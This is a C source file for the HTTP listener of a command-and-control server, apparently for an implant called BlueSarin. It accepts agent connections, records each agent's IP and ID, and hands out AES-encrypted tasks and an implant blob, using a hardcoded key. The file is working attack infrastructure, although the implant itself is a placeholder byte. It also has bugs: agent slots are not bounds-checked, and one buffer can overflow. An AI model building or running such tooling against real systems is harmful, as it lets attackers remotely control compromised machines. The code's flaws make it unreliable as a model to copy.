
#include "../utils/crypto.h"
#include <stdio.h>
#include <winsock2.h>
#include <windows.h>
#include <bcrypt.h>
#include <string.h>
#include <stdlib.h>
#include "listener_tcp.h"
#include <process.h>
#include "../utils/generate_id.h"
#include "../utils/current_time.h"
#include "../payloads/payload_main.h"
#include "../utils/logs_widget.h"


char current_time[];
char http_key[16] = "SecretKey12345";

unsigned char BlueSarinImplant[] = "\x82";






#define BUFFER_SIZE 1024
#define MAX_AGENTS 64



void encrypted_send_http(SOCKET sock, char* data, int data_len, char* key) {
    char iv[16];
    BCryptGenRandom(NULL, iv, 16, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    char encrypted[4096];
    int enc_len = sizeof(encrypted);
    aes_encrypt(data, data_len, key, iv, encrypted, &enc_len);
    int total = 16 + enc_len;
    char packet[8192];
    int header_len = snprintf(packet, sizeof(packet),
        "HTTP/1.1 200 OK\r\n"
        "Content-Length: %d\r\n"
        "\r\n",
        total);

    memcpy(packet + header_len, iv, 16);
    memcpy(packet + header_len + 16, encrypted, enc_len);

    send(sock, packet, header_len + 16 + enc_len, 0);
}

int encrypted_recv_http(SOCKET sock, char* out, int out_size, char* key) {
    char buffer[8192];
    int received = recv(sock, buffer, sizeof(buffer), 0);
    if (received <= 0) return -1;

    buffer[received] = '\0';
    char* body = strstr(buffer, "\r\n\r\n");
    if (body == NULL) return -1;
    body += 4;
    char iv[16];
    memcpy(iv, body, 16);

    int enc_len = received - (body - buffer) - 16;
    char* encrypted = body + 16;

    int dec_len = out_size;
    aes_decrypt(encrypted, enc_len, key, iv, out, &dec_len);
    out[dec_len] = '\0';
    return dec_len;
}










static unsigned __stdcall beacon_handler(void* arg) {
    AgentContext* client = arg;

    while (1) {

        char buffer[4096];

        int result = encrypted_recv_http(client->client_socket, buffer, sizeof(buffer), http_key);
        if (result <= 0) {
            client->connected = 0;
            closesocket(client->client_socket);
            return 0;
        }


        if (strcmp(buffer, "POLL") != 0) {
            printf("    %s\n", buffer);
            {
                char log_buf[512];
                snprintf(log_buf, sizeof(log_buf), "[%s] %s", client->id, buffer);
                log_this(log_buf);
            }
        }

        if (strcmp(buffer, "BlueSarinImplant") == 0) {
            encrypted_send_http(client->client_socket, (char*)BlueSarinImplant, sizeof(BlueSarinImplant)-1, http_key);
            continue;
        }


        if (client->pending_task[0] != '\0') {
            encrypted_send_http(client->client_socket, client->pending_task, strlen(client->pending_task), http_key);
            client->pending_task[0] = '\0';
        }


        else {

            

            encrypted_send_http(client->client_socket, "NOP", 3, http_key);
        }
    }
    return 0;

    


}



static unsigned __stdcall accept_thread(void* arg)
{
    srand((unsigned)time(NULL) ^ (unsigned)GetCurrentProcessId());

    Listener* listener = arg;
    for (;;) {
        SOCKET client_socket = accept(listener->listen_socket, NULL, NULL);

        if (client_socket == INVALID_SOCKET) {
            break;
        }




        AgentContext* client = calloc(1, sizeof(*client));
        client->client_socket = client_socket;
        agents[agent_count] = client;
        struct sockaddr_in addr;
        int addr_len = sizeof(addr);
        getpeername(client_socket, (struct sockaddr*)&addr, &addr_len);

        client->port = ntohs(addr.sin_port); // port
        inet_ntop(AF_INET, &addr.sin_addr, client->ip, sizeof(client->ip)); // ip
        char id[7];
        get_current_time(current_time, 9);
        strncpy_s(client->connection_time, sizeof(client->connection_time), current_time, _TRUNCATE);
        generate_id(id);
        strncpy_s(client->id, sizeof(client->id), id, _TRUNCATE);
        agent_count++;

        printf("[+] New Connection '%s' from: %s:%d\n", client->id, client->ip, client->port);
        {
            char log_buf[128];
            snprintf(log_buf, sizeof(log_buf), "HTTP Agent '%s' connected %s:%d", client->id, client->ip, client->port);
            log_this(log_buf);
        }
        client->connected = 1;

        _beginthreadex(NULL, 0, beacon_handler, client, 0, NULL);


    }
    return 0;
}



Listener* listener_start_http(char* name, unsigned short port, char* type) {
    WSADATA wsa;
    struct sockaddr_in address;


    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        printf("WSAStartup failed");
        return NULL;
    }

    Listener* listener = calloc(1, sizeof(*listener));


    if (listener == NULL) {
        WSACleanup();
        return NULL;
    }
    strncpy_s(listener->name, sizeof(listener->name), name, _TRUNCATE);
    strncpy_s(listener->type, sizeof(listener->type), type, _TRUNCATE);
    listener->port = port;





    listener->listen_socket = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (listener->listen_socket == INVALID_SOCKET) {
        printf("socket creation failed %lu", WSAGetLastError());
        WSACleanup();
        free(listener);
        return NULL;
    }

    memset(&address, 0, sizeof(address));
    address.sin_family = AF_INET;
    address.sin_addr.s_addr = htonl(INADDR_ANY);
    address.sin_port = htons(port);

    if (bind(listener->listen_socket, (struct sockaddr*)&address, sizeof(address)) == SOCKET_ERROR) {
        printf("bind failed %lu", WSAGetLastError());
        closesocket(listener->listen_socket);
        free(listener);
        WSACleanup();
        return NULL;
    }

    if (listen(listener->listen_socket, SOMAXCONN) == SOCKET_ERROR) {
        printf("listen failed %lu", WSAGetLastError());
        closesocket(listener->listen_socket);
        free(listener);
        WSACleanup();
        return NULL;
    }


    uintptr_t thread_id = _beginthreadex(NULL, 0, accept_thread, listener, 0, NULL);

    if (thread_id == 0) {
        closesocket(listener->listen_socket);
        WSACleanup();
        free(listener);
        return NULL;
    }

    listener->thread = (HANDLE)thread_id;

    printf("[+] HTTP listener '%s' runs on Port: %d\n", name, port);
    printf("[+] Listener status: active\n");
    {
        char log_buf[128];
        snprintf(log_buf, sizeof(log_buf), "HTTP listener '%s' started on port %d", name, port);
        log_this(log_buf);
    }
    return listener;


}